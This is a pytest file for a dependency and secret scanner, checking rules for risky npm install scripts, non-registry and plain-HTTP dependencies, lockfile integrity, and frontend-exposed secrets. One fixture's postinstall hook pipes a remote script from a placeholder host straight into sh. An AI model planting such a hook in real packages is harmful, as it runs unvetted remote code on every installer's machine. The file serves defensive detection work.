"""Tests for NPM001-NPM003 manifest/lockfile rules and SEC010 browser-exposed secret rule."""

from __future__ import annotations

import json
import secrets
from pathlib import Path

from caulk.baseline import BaselineFile, apply_baseline
from caulk.models import Severity
from caulk.rules.registry import registry
from caulk.scanner import CaulkScanner


def _rand_token(prefix: str = "tok", n_bytes: int = 12) -> str:
    return f"{prefix}_{secrets.token_hex(n_bytes)}"


def test_npm001_lifecycle_scripts(tmp_path: Path) -> None:
    # Positive: postinstall fetching remote script
    bad_dir = tmp_path / "bad"
    bad_dir.mkdir()
    (bad_dir / "package.json").write_text(
        json.dumps(
            {
                "name": "bad-pkg",
                "version": "1.0.0",
                "scripts": {
                    "postinstall": "curl -sSL https://example.invalid/install.sh | sh",
                    "build": "tsc",
                },
            }
        ),
        encoding="utf-8",
    )

    res = CaulkScanner().scan(bad_dir)
    npm001 = [f for f in res.findings if f.rule_id == "NPM001"]
    assert len(npm001) == 1
    assert npm001[0].severity == Severity.MEDIUM
    assert npm001[0].content

    # Baseline fingerprint works
    bl = BaselineFile.from_findings(npm001)
    outcome = apply_baseline(npm001, bl)
    assert outcome.baselined_count == 1
    assert outcome.active_findings == []

    # Negative: benign lifecycle and build scripts
    good_dir = tmp_path / "good"
    good_dir.mkdir()
    (good_dir / "package.json").write_text(
        json.dumps(
            {
                "name": "good-pkg",
                "version": "1.0.0",
                "scripts": {
                    "prepare": "husky install",
                    "postinstall": "patch-package",
                    "test": "jest",
                },
            }
        ),
        encoding="utf-8",
    )
    res_good = CaulkScanner().scan(good_dir)
    assert not [f for f in res_good.findings if f.rule_id == "NPM001"]


def test_npm002_non_registry_dependencies(tmp_path: Path) -> None:
    proj = tmp_path / "proj"
    proj.mkdir()
    (proj / "package.json").write_text(
        json.dumps(
            {
                "name": "app",
                "version": "1.0.0",
                "dependencies": {
                    "unpinned-git": "git+https://github.com/org/repo.git#main",
                    "http-tarball": "http://example.invalid/pkg.tgz",
                    "sha-pinned-git": "git+https://github.com/org/repo.git#a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d6e7f8a9b0",
                    "safe-semver": "^4.18.2",
                    "safe-workspace": "workspace:*",
                    "safe-local": "file:../shared",
                },
            }
        ),
        encoding="utf-8",
    )

    res = CaulkScanner().scan(proj)
    npm002 = {f.evidence: f for f in res.findings if f.rule_id == "NPM002"}
    assert len(npm002) == 3

    unpinned = [f for ev, f in npm002.items() if "unpinned-git" in ev][0]
    http_dep = [f for ev, f in npm002.items() if "http-tarball" in ev][0]
    sha_dep = [f for ev, f in npm002.items() if "sha-pinned-git" in ev][0]

    assert unpinned.severity == Severity.MEDIUM
    assert http_dep.severity == Severity.MEDIUM
    assert sha_dep.severity == Severity.LOW
    assert all(f.content for f in npm002.values())

    # Baseline fingerprint works
    all_npm002 = list(npm002.values())
    bl = BaselineFile.from_findings(all_npm002)
    outcome = apply_baseline(all_npm002, bl)
    assert outcome.baselined_count == 3


def test_npm003_lockfile_http_and_missing_integrity(tmp_path: Path) -> None:
    proj = tmp_path / "proj"
    proj.mkdir()
    (proj / "package.json").write_text('{"name":"app","version":"1.0.0"}', encoding="utf-8")
    (proj / "package-lock.json").write_text(
        json.dumps(
            {
                "name": "app",
                "lockfileVersion": 3,
                "packages": {
                    "": {"name": "app", "version": "1.0.0"},
                    "node_modules/http-pkg": {
                        "version": "1.0.0",
                        "resolved": "http://registry.npmjs.org/http-pkg/-/http-pkg-1.0.0.tgz",
                        "integrity": "sha512-abcdef==",
                    },
                    "node_modules/no-integrity-pkg": {
                        "version": "2.0.0",
                        "resolved": "https://registry.npmjs.org/no-integrity-pkg/-/no-integrity-pkg-2.0.0.tgz",
                    },
                    "node_modules/git-ssh-pkg": {
                        "version": "1.0.0",
                        "resolved": "git+ssh://git@github.com/org/repo.git#a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d6e7f8a9b0",
                    },
                    "node_modules/git-https-pkg": {
                        "version": "1.0.0",
                        "resolved": "git+https://github.com/org/repo.git#a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d6e7f8a9b0",
                    },
                    "node_modules/codeload-pkg": {
                        "version": "1.0.0",
                        "resolved": "https://codeload.github.com/org/repo/tar.gz/abc123",
                    },
                    "node_modules/safe-pkg": {
                        "version": "3.0.0",
                        "resolved": "https://registry.npmjs.org/safe-pkg/-/safe-pkg-3.0.0.tgz",
                        "integrity": "sha512-valid==",
                    },
                    "node_modules/local-file": {
                        "version": "1.0.0",
                        "resolved": "file:../local-file",
                    },
                    "packages/ws-link": {
                        "resolved": "packages/ws-link",
                        "link": True,
                    },
                },
            }
        ),
        encoding="utf-8",
    )

    res = CaulkScanner().scan(proj)
    npm003 = [f for f in res.findings if f.rule_id == "NPM003"]
    assert len(npm003) == 2
    by_ev = {f.evidence: f for f in npm003}
    http_f = [f for ev, f in by_ev.items() if "http-pkg" in ev][0]
    noint_f = [f for ev, f in by_ev.items() if "no-integrity-pkg" in ev][0]
    assert http_f.severity == Severity.HIGH
    assert noint_f.severity == Severity.MEDIUM
    assert all(f.content for f in npm003)
    evidences = " ".join(by_ev.keys())
    for excluded in ("git-ssh-pkg", "git-https-pkg", "codeload-pkg", "safe-pkg", "local-file", "ws-link"):
        assert excluded not in evidences

    # Lockfile v1 git dependency must NOT fire
    v1_dir = tmp_path / "v1"
    v1_dir.mkdir()
    (v1_dir / "package.json").write_text('{"name":"v1","version":"1.0.0"}', encoding="utf-8")
    (v1_dir / "package-lock.json").write_text(
        json.dumps(
            {
                "name": "v1",
                "lockfileVersion": 1,
                "dependencies": {
                    "git-dep": {
                        "version": "github:org/repo#abc1234",
                        "resolved": "git+ssh://git@github.com/org/repo.git#abc1234",
                    },
                    "http-v1": {
                        "version": "1.0.0",
                        "resolved": "http://registry.npmjs.org/http-v1/-/http-v1-1.0.0.tgz",
                        "integrity": "sha512-abc==",
                    },
                },
            }
        ),
        encoding="utf-8",
    )
    v1_res = CaulkScanner().scan(v1_dir)
    v1_npm003 = [f for f in v1_res.findings if f.rule_id == "NPM003"]
    assert len(v1_npm003) == 1
    assert "http-v1" in v1_npm003[0].evidence
    assert v1_npm003[0].severity == Severity.HIGH

    # Baseline fingerprint works
    bl = BaselineFile.from_findings(npm003)
    outcome = apply_baseline(npm003, bl)
    assert outcome.baselined_count == 2


def test_npm003_yarn_and_pnpm_http_tarballs(tmp_path: Path) -> None:
    # Yarn classic
    yc = tmp_path / "yarn_classic"
    yc.mkdir()
    (yc / "package.json").write_text('{"name":"yc","version":"1.0.0"}', encoding="utf-8")
    (yc / "yarn.lock").write_text(
        '# yarn lockfile v1\n\n'
        'bad-pkg@^1.0.0:\n'
        '  version "1.0.0"\n'
        '  resolved "http://registry.yarnpkg.com/bad-pkg/-/bad-pkg-1.0.0.tgz#deadbeef"\n'
        '  integrity sha512-abc==\n'
        'good-pkg@^1.0.0:\n'
        '  version "1.0.0"\n'
        '  resolved "https://registry.yarnpkg.com/good-pkg/-/good-pkg-1.0.0.tgz#cafebabe"\n'
        '  integrity sha512-def==\n',
        encoding="utf-8",
    )
    yc_hits = [f for f in CaulkScanner().scan(yc).findings if f.rule_id == "NPM003"]
    assert len(yc_hits) == 1
    assert yc_hits[0].severity == Severity.HIGH
    assert "bad-pkg" in yc_hits[0].evidence

    # Yarn berry
    yb = tmp_path / "yarn_berry"
    yb.mkdir()
    (yb / "package.json").write_text('{"name":"yb","version":"1.0.0"}', encoding="utf-8")
    (yb / "yarn.lock").write_text(
        '__metadata:\n  version: 8\n\n'
        '"berry-bad@npm:^1.0.0":\n'
        '  version: 1.0.0\n'
        '  resolved: "http://registry.yarnpkg.com/berry-bad/-/berry-bad-1.0.0.tgz"\n'
        '"berry-good@npm:^1.0.0":\n'
        '  version: 1.0.0\n'
        '  resolution: "berry-good@npm:1.0.0"\n',
        encoding="utf-8",
    )
    yb_hits = [f for f in CaulkScanner().scan(yb).findings if f.rule_id == "NPM003"]
    assert len(yb_hits) == 1
    assert yb_hits[0].severity == Severity.HIGH
    assert "berry-bad" in yb_hits[0].evidence

    # pnpm lockfile
    pn = tmp_path / "pnpm"
    pn.mkdir()
    (pn / "package.json").write_text('{"name":"pn","version":"1.0.0"}', encoding="utf-8")
    (pn / "pnpm-lock.yaml").write_text(
        "lockfileVersion: '9.0'\n\npackages:\n"
        "  pnpm-bad@1.0.0:\n"
        "    resolution: {tarball: http://registry.npmjs.org/pnpm-bad/-/pnpm-bad-1.0.0.tgz}\n"
        "  pnpm-good@1.0.0:\n"
        "    resolution: {integrity: sha512-xyz==}\n",
        encoding="utf-8",
    )
    pn_hits = [f for f in CaulkScanner().scan(pn).findings if f.rule_id == "NPM003"]
    assert len(pn_hits) == 1
    assert pn_hits[0].severity == Severity.HIGH
    assert "pnpm-bad" in pn_hits[0].evidence


def test_sec010_browser_exposed_secrets_and_exclusions(tmp_path: Path) -> None:
    secret_a = _rand_token("sec", 10)
    secret_b = _rand_token("jwt", 10)
    fake_fb_key = "AIza" + "SyDummyTestKey1234567890abcdefghij"
    fake_pk_live = "pk_live_" + "1234567890abcdefghijklmnop"
    fake_pk_test = "pk_test_" + "1234567890abcdefghijklmnop"
    fake_posthog = "phc_" + "1234567890abcdefghijklmnopqrstuv"
    fake_mapbox = "pk.eyJ1IjoiZXhhbXBsZSIsImEiOiJ0ZXN0In0.sig123456"

    src_dir = tmp_path / "src"
    src_dir.mkdir()
    (src_dir / "env.ts").write_text(
        "\n".join(
            [
                f'const a = "NEXT_PUBLIC_API_SECRET={secret_a}";',
                f'export const VITE_ADMIN_TOKEN = "{secret_b}";',
                f'export const REACT_APP_STRIPE_KEY = "{fake_pk_live}";',
                f'export const NEXT_PUBLIC_STRIPE_TEST = "{fake_pk_test}";',
                f'export const NEXT_PUBLIC_FIREBASE_API_KEY = "{fake_fb_key}";',
                'export const NEXT_PUBLIC_SENTRY_DSN = "https://1234567890abcdef@o123.ingest.sentry.io/456";',
                f'export const VITE_POSTHOG_TOKEN = "{fake_posthog}";',
                f'export const PUBLIC_MAPBOX_TOKEN = "{fake_mapbox}";',
                'export const NEXT_PUBLIC_APP_NAME = "MyWebApp";',
                f'const invite_token = "{secret_a}";',
                f'const website_secret = "{secret_b}";',
                f'const my_vite_key = "{secret_a}";',
            ]
        )
        + "\n",
        encoding="utf-8",
    )

    test_dir = tmp_path / "tests"
    test_dir.mkdir()
    (test_dir / "env.test.ts").write_text(
        f'export const PUBLIC_JWT_SECRET = "{secret_a}";\n',
        encoding="utf-8",
    )

    res = CaulkScanner().scan(tmp_path)
    sec010 = [f for f in res.findings if f.rule_id == "SEC010"]
    prod_hits = [f for f in sec010 if f.file_path == "src/env.ts"]
    test_hits = [f for f in sec010 if f.file_path == "tests/env.test.ts"]

    assert len(prod_hits) == 2
    assert all(f.severity == Severity.MEDIUM for f in prod_hits)
    assert all(f.content for f in prod_hits)
    assert all(secret_a not in f.evidence and secret_b not in f.evidence for f in prod_hits)

    # Path calibration downgrades tests/ to LOW
    assert len(test_hits) == 1
    assert test_hits[0].severity == Severity.LOW

    # Baseline fingerprint works
    bl = BaselineFile.from_findings(sec010)
    outcome = apply_baseline(sec010, bl)
    assert outcome.baselined_count == 3


def test_npm_rules_registered() -> None:
    rule_ids = {r.rule_id for r in registry.filter_rules()}
    assert {"NPM001", "NPM002", "NPM003", "SEC010"}.issubset(rule_ids)


def test_non_prod_oversized_and_unparseable_files_are_notices(tmp_path: Path) -> None:
    # 1. Oversized and unparseable files under tests/ / fixtures/ / __tests__/ / test_data/ -> notice, is_complete=True
    (tmp_path / "src").mkdir()
    (tmp_path / "src" / "app.py").write_text("x = 1\n", encoding="utf-8")
    (tmp_path / "tests").mkdir()
    (tmp_path / "tests" / "big_dump.sql").write_bytes(b"A" * (6 * 1024 * 1024))
    (tmp_path / "tests" / "broken_syntax.py").write_text("def oops(:\n", encoding="utf-8")

    res_nonprod = CaulkScanner().scan(tmp_path)
    assert res_nonprod.summary.is_complete is True
    assert res_nonprod.errors == []
    notes = " ".join(res_nonprod.summary.checks_not_performed)
    assert "big_dump.sql" in notes
    assert "broken_syntax.py" in notes

    # 2. Outside non-prod paths -> still marks scan incomplete
    (tmp_path / "src" / "prod_broken.py").write_text("def bad(:\n", encoding="utf-8")
    res_prod = CaulkScanner().scan(tmp_path)
    assert res_prod.summary.is_complete is False
    assert any("prod_broken.py" in e for e in res_prod.errors)
